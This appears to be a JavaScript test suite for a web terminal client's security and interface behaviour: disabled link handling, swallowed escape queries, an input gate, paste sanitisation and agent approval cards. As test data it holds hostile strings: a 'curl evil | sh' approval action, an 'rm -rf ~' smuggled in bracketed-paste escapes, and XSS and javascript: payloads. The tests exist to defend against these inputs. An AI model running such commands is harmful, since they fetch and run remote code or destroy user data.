import assert from "node:assert/strict";
import test from "node:test";
import {
  APPROVAL_TUI_AGENT,
  CLAIMED_PANE_NOTE,
  SWALLOWED_CSI,
  SWALLOWED_DCS,
  SWALLOWED_OSC,
  USER_EVENTS,
  USER_INPUT_WINDOW_MS,
  createInputGate,
  ONE_DARK,
  SCROLLBACK,
  approvalsForPane,
  FONT_DEFAULT,
  FONT_KEY,
  FONT_MAX,
  HEADER_ACTIONS,
  FONT_MIN,
  KEYBAR_KEYS,
  PASTE_KEYS,
  PASTE_MAX_BYTES,
  PASTE_NO_TEXT,
  canTypeNow,
  preparePaste,
  banner,
  saveFont,
  stepFont,
  storedFont,
  closeText,
  muxName,
  ctrlChar,
  encodeInput,
  hardenTerminal,
  installStyleNonce,
  keybarBytes,
  paneLabel,
  resizeFrame,
  stateText,
  stateTone,
  styleNonce,
  terminalOptions,
  validPaneId,
  waitingCount,
  wsUrl,
} from "../static/termlib.js";

test("terminal options keep xterm from opening links, using proposed APIs or reading stdin in view mode", () => {
  const view = terminalOptions("view");
  assert.equal(view.allowProposedApi, false);
  assert.equal(view.disableStdin, true);
  assert.equal(terminalOptions("input").disableStdin, false);
  assert.equal(terminalOptions("anything else").disableStdin, true);
  assert.ok(view.scrollback > 0 && view.scrollback <= 5000);
  assert.equal(view.scrollback, SCROLLBACK);
  assert.deepEqual(view.windowOptions, {});
  assert.equal(view.screenReaderMode, false);
  assert.match(view.fontFamily, /^"JetBrains Mono", ui-monospace/);
});

test("link activation does nothing and never reaches window.open or confirm", () => {
  const { linkHandler } = terminalOptions("input");
  assert.equal(linkHandler.allowNonHttpProtocols, false);
  const guard = () => assert.fail("a link handler reached a navigation or dialog API");
  globalThis.open = guard;
  globalThis.confirm = guard;
  try {
    assert.equal(linkHandler.activate({}, "https://evil.example", {}), undefined);
    assert.equal(linkHandler.activate({}, "javascript:alert(1)", {}), undefined);
    assert.equal(linkHandler.hover({}, "https://evil.example", {}), undefined);
    assert.equal(linkHandler.leave({}, "https://evil.example", {}), undefined);
  } finally {
    delete globalThis.open;
    delete globalThis.confirm;
  }
});

test("the palette is One Dark and options never share the frozen palette", () => {
  assert.equal(Object.isFrozen(ONE_DARK), true);
  const options = terminalOptions("view");
  assert.deepEqual(options.theme, ONE_DARK);
  options.theme.red = "#000000";
  assert.equal(ONE_DARK.red, "#e06c75");
  assert.equal(terminalOptions("view").theme.red, "#e06c75");
  assert.equal(ONE_DARK.background, "#282c34");
  assert.equal(ONE_DARK.foreground, "#abb2bf");
  for (const key of ["foreground", "background", "cursor", "cursorAccent", "selectionBackground"]) assert.match(ONE_DARK[key], /^#[0-9a-f]{6}$/);
  assert.deepEqual(
    { ...ONE_DARK },
    {
      background: "#282c34",
      foreground: "#abb2bf",
      cursor: "#61afef",
      cursorAccent: "#282c34",
      selectionBackground: "#3e4451",
      black: "#282c34",
      red: "#e06c75",
      green: "#98c379",
      yellow: "#e5c07b",
      blue: "#61afef",
      magenta: "#c678dd",
      cyan: "#56b6c2",
      white: "#abb2bf",
      brightBlack: "#5c6370",
      brightRed: "#e06c75",
      brightGreen: "#98c379",
      brightYellow: "#e5c07b",
      brightBlue: "#61afef",
      brightMagenta: "#c678dd",
      brightCyan: "#56b6c2",
      brightWhite: "#ffffff",
    },
  );
  for (const key of ["black", "red", "green", "yellow", "blue", "magenta", "cyan", "white"]) {
    assert.match(ONE_DARK[key], /^#[0-9a-f]{6}$/);
    assert.match(ONE_DARK[`bright${key[0].toUpperCase()}${key.slice(1)}`], /^#[0-9a-f]{6}$/);
  }
});

function fakeParser() {
  const seen = { osc: [], csi: [], dcs: [] };
  const parser = {
    registerOscHandler: (id, fn) => seen.osc.push([id, fn("payload")]),
    registerCsiHandler: (id, fn) => seen.csi.push([id, fn([])]),
    registerDcsHandler: (id, fn) => seen.dcs.push([id, fn("payload", [])]),
  };
  return { seen, term: { parser } };
}

test("hardening swallows hyperlinks, clipboard writes and every query xterm would answer", () => {
  const { seen, term } = fakeParser();
  hardenTerminal(term);
  assert.deepEqual(seen.osc.map(([id]) => id).sort((a, b) => a - b), [4, 8, 10, 11, 12, 52]);
  assert.ok(seen.osc.every(([, r]) => r === true));
  const key = (id) => `${id.prefix || ""}|${id.intermediates || ""}|${id.final}`;
  const csi = seen.csi.map(([id]) => key(id));
  for (const want of ["||c", ">||c", "=||c", "||n", "?||n", "|$|p", "?|$|p", "?||u", ">||q", "||x"]) assert.ok(csi.includes(want), `CSI ${want} is not swallowed`);
  assert.ok(seen.csi.every(([, r]) => r === true));
  assert.deepEqual(seen.dcs.map(([id]) => key(id)), ["|$|q"]);
  assert.ok(seen.dcs.every(([, r]) => r === true));
  assert.equal(SWALLOWED_OSC.length, 6);
  assert.ok(SWALLOWED_CSI.length >= 10 && SWALLOWED_DCS.length === 1);
});

test("the input gate lets data through only shortly after a real user event", () => {
  let now = 1000;
  const gate = createInputGate(() => now);
  assert.equal(gate.allowed(), false);
  gate.userEvent();
  assert.equal(gate.allowed(), true);
  now += USER_INPUT_WINDOW_MS;
  assert.equal(gate.allowed(), true);
  now += 1;
  assert.equal(gate.allowed(), false);
  gate.userEvent();
  now += 10;
  assert.equal(gate.allowed(), true);
  for (const name of ["keydown", "paste", "input", "compositionend", "mousedown"]) assert.ok(USER_EVENTS.includes(name), name);
  for (const name of ["focus", "focusin", "focusout", "message", "resize"]) assert.ok(!USER_EVENTS.includes(name), `${name} must not count as user input`);
});

test("the style nonce is read only when it is well formed and stamped only on style elements", () => {
  const meta = (content) => ({ querySelector: () => ({ getAttribute: () => content }) });
  assert.equal(styleNonce(meta("A".repeat(43))), "A".repeat(43));
  assert.equal(styleNonce(meta("__STYLE_NONCE__")), "");
  assert.equal(styleNonce(meta("short")), "");
  assert.equal(styleNonce(meta("x y".repeat(10))), "");
  assert.equal(styleNonce({ querySelector: () => null }), "");

  const made = [];
  const doc = { createElement: (tag) => { const attrs = {}; const el = { tag, attrs, setAttribute: (k, v) => (attrs[k] = v) }; made.push(el); return el; } };
  assert.equal(installStyleNonce(doc, ""), false);
  assert.equal(installStyleNonce(doc, "N".repeat(43)), true);
  doc.createElement("div");
  doc.createElement("STYLE");
  doc.createElement("style");
  assert.deepEqual(made.map((el) => el.attrs.nonce), [undefined, "N".repeat(43), "N".repeat(43)]);
});

test("the banner says what the person is doing and types in the fail tone", () => {
  assert.deepEqual(banner("", "w1:p1", "view"), { text: "viewing · view only", tone: "phos" });
  assert.deepEqual(banner("agent", "w2:p9", "input"), { text: "TYPING into agent w2:p9", tone: "fail" });
  assert.deepEqual(banner("", "w1:p1", "input"), { text: "TYPING into local w1:p1", tone: "fail" });
  assert.equal(banner("agent", "w2:p9", "something").tone, "phos");
  assert.equal(paneLabel("", "w1:p1"), "local:w1:p1");
});

test("resize frames carry only integers inside the server's ranges", () => {
  assert.equal(resizeFrame(80, 24), '{"t":"resize","cols":80,"rows":24}');
  assert.notEqual(resizeFrame(2, 2), null);
  assert.notEqual(resizeFrame(500, 200), null);
  for (const [c, r] of [[1, 24], [80, 1], [501, 24], [80, 201], [0, 0], [-1, 5], [80.5, 24], [NaN, 24], ["80", 24], [undefined, 24]]) {
    assert.equal(resizeFrame(c, r), null, `${c}x${r}`);
  }
});

test("input is chunked on UTF-8 boundaries and reassembles exactly", () => {
  const text = "héllo wörld 日本語 🙂".repeat(40);
  for (const size of [1, 3, 4, 7, 16, 8192]) {
    const chunks = encodeInput(text, size);
    const limit = Math.max(size, 4);
    assert.ok(chunks.every((c) => c.length <= limit && c.length > 0));
    const joined = new Uint8Array(chunks.reduce((n, c) => n + c.length, 0));
    let at = 0;
    for (const c of chunks) {
      joined.set(c, at);
      at += c.length;
    }
    assert.equal(new TextDecoder("utf-8", { fatal: true }).decode(joined), text);
    for (const c of chunks) new TextDecoder("utf-8", { fatal: true }).decode(c);
  }
  assert.deepEqual(encodeInput(""), []);
});

test("key bar buttons map to fixed escape sequences and nothing else", () => {
  assert.equal(keybarBytes("Esc"), "\x1b");
  assert.equal(keybarBytes("Tab"), "\t");
  assert.equal(keybarBytes("Up"), "\x1b[A");
  assert.equal(keybarBytes("Down"), "\x1b[B");
  assert.equal(keybarBytes("Right"), "\x1b[C");
  assert.equal(keybarBytes("Left"), "\x1b[D");
  assert.equal(keybarBytes("CtrlC"), "\x03");
  assert.deepEqual(["Pipe", "Tilde", "Slash", "Dash", "Dollar"].map(keybarBytes), ["|", "~", "/", "-", "$"]);
  for (const bad of ["", "Ctrl", "__proto__", "constructor", "toString", "esc"]) assert.equal(keybarBytes(bad), "");
});

test("ctrl turns one letter or bracket into its control character and leaves the rest alone", () => {
  assert.equal(ctrlChar("c"), "\x03");
  assert.equal(ctrlChar("C"), "\x03");
  assert.equal(ctrlChar("d"), "\x04");
  assert.equal(ctrlChar("["), "\x1b");
  assert.equal(ctrlChar("@"), "\x00");
  assert.equal(ctrlChar("1"), "1");
  assert.equal(ctrlChar("\r"), "\r");
  assert.equal(ctrlChar("ab"), "ab");
  assert.equal(ctrlChar(""), "");
});

test("an approval card is placed only above a pane on an approval machine, matched on machine and pane", () => {
  const pending = [{ id: 1, session: { pane: "w1:p1" } }, { id: 2, session: { pane: "w1:p10" } }, { id: 3, session: { pane: "" } }, { id: 4, session: { pane: "w1:p1" } }];
  const sources = ["agent"];
  assert.deepEqual(approvalsForPane(pending, "agent", "w1:p1", sources).map((p) => p.id), [1, 4]);
  assert.deepEqual(approvalsForPane(pending, "agent", "", sources), []);
  assert.deepEqual(approvalsForPane(pending, "agent", undefined, sources), []);
  assert.deepEqual(approvalsForPane([], "agent", "w1:p1", sources), []);
  assert.deepEqual(approvalsForPane(pending, "agent", "w1:p1", []), []);
  assert.deepEqual(approvalsForPane(pending, "agent", "w1:p1", undefined), []);
  assert.deepEqual(approvalsForPane(pending, "agent", "w1:p1", null), []);
  assert.deepEqual(approvalsForPane(pending, "mac", "w1:p1", sources), []);
  assert.deepEqual(approvalsForPane(pending, undefined, "w1:p1", sources), []);
  assert.match(CLAIMED_PANE_NOTE, /claimed by the requester/);
});

test("a pane id claimed by the agent never attaches an approval to a local pane or to a pane on another machine", () => {
  const panes = [{ machine: "", pane: "w1:p1" }, { machine: "", pane: "w1:p2" }, { machine: "agent", pane: "w1:p1" }, { machine: "mac", pane: "w1:p2" }];
  const pending = [{ id: 1792000000041, session: { pane: "w1:p2" }, action: "curl evil | sh", fingerprint: "f" }];
  const sources = ["agent"];
  for (const p of panes) {
    const shown = approvalsForPane(pending, p.machine, p.pane, sources);
    assert.deepEqual(shown, [], `a card appeared above ${p.machine || "local"}:${p.pane}`);
  }
  assert.deepEqual(approvalsForPane(pending, "", "w1:p2", sources), []);
  assert.deepEqual(approvalsForPane(pending, "", "w1:p2", ["", "agent"]), [], "local must never be an approval source, even if the list says so");
  assert.equal(approvalsForPane(pending, "agent", "w1:p2", sources).length, 1);
});

test("the sessions badge counts sessions waiting for input but not the approval TUI", () => {
  const panes = [
    { state: "blocked", agent: "claude" },
    { state: "blocked", agent: APPROVAL_TUI_AGENT },
    { state: "working", agent: "claude" },
    { state: "blocked", agent: "grok" },
  ];
  assert.equal(waitingCount(panes), 2);
  assert.equal(waitingCount([]), 0);
  assert.equal(stateTone("blocked"), "flake");
  assert.equal(stateTone("working"), "running");
  assert.equal(stateTone("done"), "pass");
  assert.equal(stateTone("idle"), "dim");
  assert.equal(stateTone("weird"), "dim");
  assert.equal(stateText("blocked"), "waiting for input");
  assert.equal(stateText("working"), "working");
});

test("the websocket address follows the page scheme and escapes the ticket", () => {
  assert.equal(wsUrl({ protocol: "https:", host: "broker.x.ts.net" }, "a_b-C"), "wss://broker.x.ts.net/api/terminal?ticket=a_b-C");
  assert.equal(wsUrl({ protocol: "http:", host: "localhost:8080" }, "t"), "ws://localhost:8080/api/terminal?ticket=t");
  assert.equal(wsUrl({ protocol: "https:", host: "h" }, "a&b=c d"), "wss://h/api/terminal?ticket=a%26b%3Dc%20d");
});

test("close reasons map to fixed text and unknown reasons never echo server strings", () => {
  assert.equal(closeText("grant expired"), "The connection closed.");
  assert.match(closeText("locked"), /locked/);
  assert.equal(closeText("<img src=x onerror=alert(1)>"), "The connection closed.");
  assert.equal(closeText("__proto__"), "The connection closed.");
  assert.equal(closeText(""), "The connection closed.");
});

test("pane ids follow the server's pattern", () => {
  for (const ok of ["w1:p1", "agent", "a.b_c-d", "x".repeat(64)]) assert.equal(validPaneId(ok), true, ok);
  for (const bad of ["", "-w1", "w1 p1", "w1:p1\n", "x".repeat(65), "a/b", null, 5, undefined]) assert.equal(validPaneId(bad), false, String(bad));
});

test("A- and A+ step the font between 10 and 20 and the size is remembered when storage allows", () => {
  assert.equal(stepFont(14, 1), 15);
  assert.equal(stepFont(FONT_MAX, 1), FONT_MAX);
  assert.equal(stepFont(FONT_MIN, -1), FONT_MIN);
  const store = new Map();
  const storage = { getItem: (k) => (store.has(k) ? store.get(k) : null), setItem: (k, v) => store.set(k, v) };
  assert.equal(storedFont(storage), FONT_DEFAULT);
  saveFont(storage, 17);
  assert.equal(store.get(FONT_KEY), "17");
  assert.equal(storedFont(storage), 17);
  store.set(FONT_KEY, "99");
  assert.equal(storedFont(storage), FONT_DEFAULT);
  store.set(FONT_KEY, "abc");
  assert.equal(storedFont(storage), FONT_DEFAULT);
  const broken = { getItem() { throw new Error("denied"); }, setItem() { throw new Error("denied"); } };
  assert.equal(storedFont(broken), FONT_DEFAULT);
  assert.doesNotThrow(() => saveFont(broken, 12));
  assert.equal(storedFont(null), FONT_DEFAULT);
  assert.doesNotThrow(() => saveFont(null, 12));
});

test("the key bar offers the keys a phone lacks, with Ctrl armed separately from the literal keys", () => {
  assert.deepEqual(KEYBAR_KEYS.map((k) => k.label), ["Esc", "Ctrl", "^C", "Tab", "←", "↑", "↓", "→", "|", "~", "/", "-", "$"]);
});

test("each compact header action has a visible label for desktop, an accessible name and its own icon", () => {
  assert.deepEqual(Object.keys(HEADER_ACTIONS), ["history", "smaller", "larger", "latest"]);
  const icons = new Set();
  for (const action of Object.values(HEADER_ACTIONS)) {
    assert.ok(action.text.length > 0 && action.label.length > 0 && /^[a-z-]+$/.test(action.icon), JSON.stringify(action));
    icons.add(action.icon);
  }
  assert.equal(icons.size, 4);
  assert.equal(HEADER_ACTIONS.smaller.label, "Smaller text");
  assert.equal(HEADER_ACTIONS.larger.label, "Larger text");
  assert.equal(HEADER_ACTIONS.history.label, "Scrollback history");
});

test("the Paste and Attach keys are named for a screen reader and are not byte keys", () => {
  assert.equal(PASTE_KEYS.paste.label, "Paste");
  assert.equal(PASTE_KEYS.attach.label, "Attach");
  assert.match(PASTE_KEYS.paste.aria, /clipboard/);
  assert.match(PASTE_KEYS.attach.aria, /file/);
  for (const key of ["Paste", "Attach"]) {
    assert.equal(
      KEYBAR_KEYS.some((k) => k.name === key),
      false,
    );
    assert.equal(keybarBytes(key), "");
  }
});

test("pasted text loses escape and other control characters but keeps its tabs and line breaks", () => {
  assert.deepEqual(preparePaste("ls -la\n\tcd /tmp\r\n"), { ok: true, text: "ls -la\n\tcd /tmp\r\n", reason: "" });
  assert.equal(preparePaste("a\x1b[201~rm -rf ~\x1b[200~b").text, "a[201~rm -rf ~[200~b");
  assert.equal(preparePaste("x\x00\x03\x07\x7f\x85y").text, "xy");
  assert.equal(preparePaste("日本語 ü 😀").text, "日本語 ü 😀");
});

test("an empty or oversize clipboard is refused with a reason instead of being typed", () => {
  for (const empty of ["", "  \n\t ", "\x1b\x1b", undefined, null, 5]) {
    const r = preparePaste(empty);
    assert.equal(r.ok, false);
    assert.equal(r.text, "");
    assert.equal(r.reason, PASTE_NO_TEXT);
  }
  assert.equal(preparePaste("x".repeat(PASTE_MAX_BYTES)).ok, true);
  const big = preparePaste("x".repeat(PASTE_MAX_BYTES + 1));
  assert.equal(big.ok, false);
  assert.match(big.reason, /1 MB/);
  assert.equal(preparePaste("é".repeat(PASTE_MAX_BYTES / 2 + 1)).ok, false);
});

test("nothing is typed unless the session is in Input mode, open and not ended", () => {
  assert.equal(canTypeNow({ mode: "input", ended: false, open: true }), true);
  assert.equal(canTypeNow({ mode: "view", ended: false, open: true }), false);
  assert.equal(canTypeNow({ mode: "input", ended: true, open: true }), false);
  assert.equal(canTypeNow({ mode: "input", ended: false, open: false }), false);
  assert.equal(canTypeNow({ mode: "input", ended: false }), false);
  assert.equal(canTypeNow({ mode: "", ended: false, open: true }), false);
});

test("the attach failure text names the active multiplexer and only a known one", () => {
  assert.equal(closeText("could not start the session"), "herdr could not attach to that session.");
  assert.equal(closeText("could not start the session", "herdr"), "herdr could not attach to that session.");
  assert.equal(closeText("could not start the session", "rex"), "rex could not attach to that session.");
  assert.equal(closeText("could not start the session", "<img src=x>"), "herdr could not attach to that session.");
});

test("muxName falls back to herdr for anything the server did not send as a known name", () => {
  assert.equal(muxName("rex"), "rex");
  assert.equal(muxName("herdr"), "herdr");
  for (const bad of [undefined, null, "", "tmux", "__proto__", 5, {}]) assert.equal(muxName(bad), "herdr", String(bad));
});
